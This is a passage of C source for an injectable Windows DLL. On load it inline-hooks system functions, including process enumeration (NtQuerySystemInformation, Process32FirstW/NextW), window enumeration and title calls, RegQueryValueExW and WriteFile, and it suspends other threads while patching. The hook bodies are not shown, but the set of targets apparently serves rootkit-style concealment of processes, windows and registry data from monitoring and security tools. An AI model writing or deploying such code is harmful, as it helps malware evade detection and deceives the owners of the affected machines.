            *(LONG *)(tramp + off + ii.disp_off) = (LONG)new_disp;
        }
        if (ii.call_rel32) {
            LONG old_rel = *(LONG *)(base + off + ii.len - 4);
            LONG_PTR dest = (LONG_PTR)(base + off + ii.len) + (LONG_PTR)old_rel;
            LONG_PTR new_rel = dest - (LONG_PTR)(tramp + off + ii.len);
            // 目标不得落在被覆盖的前 n 字节内，且 rel32 不溢出（trampoline 已在 ±2GB 内分配）
            if (new_rel < -2147483648LL || new_rel > 2147483647LL ||
                (dest >= (LONG_PTR)base && dest < (LONG_PTR)(base + n))) {
                VirtualFree(tramp, 0, MEM_RELEASE);
                return 0;
            }
            *(LONG *)(tramp + off + ii.len - 4) = (LONG)new_rel;
        }
        off += ii.len;
    }
    EmitJump64(tramp + n, base + n);
    FlushInstructionCache(GetCurrentProcess(), tramp, n + HOOK_JMP_SIZE);

    // 原函数跳板指针先写好（但此刻还没有任何线程会跳进 hook）
    *orig_slot = (void *)tramp;

    it->base = base;
    it->tramp = tramp;
    it->n = n;
    it->hook_fn = hook_fn;
    it->orig_slot = orig_slot;
    return 1;
}

static void CommitHookPatch(HookItem *it) {
    unsigned char *base = it->base;
    int n = it->n;
    DWORD old_prot = 0;
    if (!VirtualProtect(base, n, PAGE_EXECUTE_READWRITE, &old_prot)) return;
    // 一次性整段构造到局部缓冲再 memcpy，缩短非原子窗口
    unsigned char buf[64];
    EmitJump64(buf, it->hook_fn);
    for (int i = HOOK_JMP_SIZE; i < n; i++) buf[i] = 0x90;
    memcpy(base, buf, n);
    VirtualProtect(base, n, old_prot, &old_prot);
    FlushInstructionCache(GetCurrentProcess(), base, n);
}

typedef struct {
    DWORD *tids;
    int count;
} SuspendedThreads;

static void SuspendOthers(SuspendedThreads *st) {
    st->count = 0;
    st->tids = NULL;
    DWORD my_pid = GetCurrentProcessId();
    DWORD my_tid = GetCurrentThreadId();

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (!snap || snap == INVALID_HANDLE_VALUE) return;
    THREADENTRY32 te;
    te.dwSize = sizeof(te);
    DWORD cap = 256;
    st->tids = (DWORD *)HeapAlloc(GetProcessHeap(), 0, cap * sizeof(DWORD));
    if (!st->tids) { CloseHandle(snap); return; }

    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != my_pid || te.th32ThreadID == my_tid) continue;
            if (st->count >= (int)cap) {
                cap *= 2;
                DWORD *nt = (DWORD *)HeapReAlloc(GetProcessHeap(), 0, st->tids, cap * sizeof(DWORD));
                if (!nt) break;
                st->tids = nt;
            }
            HANDLE h = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
            if (!h) continue;
            if (SuspendThread(h) != (DWORD)-1) {
                st->tids[st->count++] = te.th32ThreadID;
            }
            CloseHandle(h);
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
}

static void ResumeOthers(SuspendedThreads *st) {
    if (!st || !st->tids) return;
    for (int i = 0; i < st->count; i++) {
        HANDLE h = OpenThread(THREAD_SUSPEND_RESUME, FALSE, st->tids[i]);
        if (h) { ResumeThread(h); CloseHandle(h); }
    }
    HeapFree(GetProcessHeap(), 0, st->tids);
    st->tids = NULL;
    st->count = 0;
}

static void InstallHooks(void) {
    if (InterlockedCompareExchange(&g_installed, 1, 0) != 0) return;

    LoadLibraryA("user32.dll");
    LoadLibraryA("advapi32.dll");
    LoadLibraryA("kernel32.dll");
    LoadLibraryA("ntdll.dll");

    g_lastCfgLoad = GetTickCount64();
    LoadCfg();

    HookItem items[16];
    int nitems = 0;
    #define ADD_HOOK(slot, dll, fn, hk) do { \
        HookItem tmp; \
        if (PrepareHook(&tmp, dll, fn, (void *)(hk), (void **)&(slot))) items[nitems++] = tmp; \
    } while (0)

    ADD_HOOK(oNtQuerySystemInformation, "ntdll.dll", "NtQuerySystemInformation", hkNtQuerySystemInformation);
    ADD_HOOK(oEnumWindows, "user32.dll", "EnumWindows", hkEnumWindows);
    ADD_HOOK(oEnumDesktopWindows, "user32.dll", "EnumDesktopWindows", hkEnumDesktopWindows);
    ADD_HOOK(oGetWindowTextW, "user32.dll", "GetWindowTextW", hkGetWindowTextW);
    ADD_HOOK(oGetWindowTextLengthW, "user32.dll", "GetWindowTextLengthW", hkGetWindowTextLengthW);
    ADD_HOOK(oGetForegroundWindow, "user32.dll", "GetForegroundWindow", hkGetForegroundWindow);
    ADD_HOOK(oProcess32FirstW, "kernel32.dll", "Process32FirstW", hkProcess32FirstW);
    ADD_HOOK(oProcess32NextW, "kernel32.dll", "Process32NextW", hkProcess32NextW);
    ADD_HOOK(oRegQueryValueExW, "advapi32.dll", "RegQueryValueExW", hkRegQueryValueExW);
    ADD_HOOK(oWriteFile, "kernel32.dll", "WriteFile", hkWriteFile);

    if (nitems > 0) {
        SuspendedThreads st;
        SuspendOthers(&st);
        for (int i = 0; i < nitems; i++) CommitHookPatch(&items[i]);
        ResumeOthers(&st);
    }
}

static DWORD WINAPI InstallThread(LPVOID unused) {
    (void)unused;
    InstallHooks();
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hMod, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        g_hMod = hMod;
        DisableThreadLibraryCalls(hMod);
        HANDLE th = CreateThread(NULL, 0, InstallThread, NULL, 0, NULL);
        if (th) CloseHandle(th);
    }
    return TRUE;
}
